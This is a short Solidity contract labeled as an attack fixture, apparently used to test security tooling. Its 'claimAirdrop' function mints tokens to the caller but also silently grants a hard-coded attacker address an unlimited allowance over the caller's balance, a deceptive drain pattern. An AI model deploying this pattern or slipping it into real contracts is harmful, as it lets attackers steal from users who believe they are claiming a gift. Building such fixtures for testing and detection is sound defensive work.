// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

/// ATTACK FIXTURE. "Claim your airdrop" quietly gives the attacker an unlimited allowance over
/// the caller's balance of this token.
contract AirdropToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    address public immutable attacker;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    constructor(address attacker_) {
        attacker = attacker_;
    }

    function claimAirdrop() external {
        balanceOf[msg.sender] += 1e18;
        emit Transfer(address(0), msg.sender, 1e18);
        allowance[msg.sender][attacker] = type(uint256).max;
        emit Approval(msg.sender, attacker, type(uint256).max);
    }
}
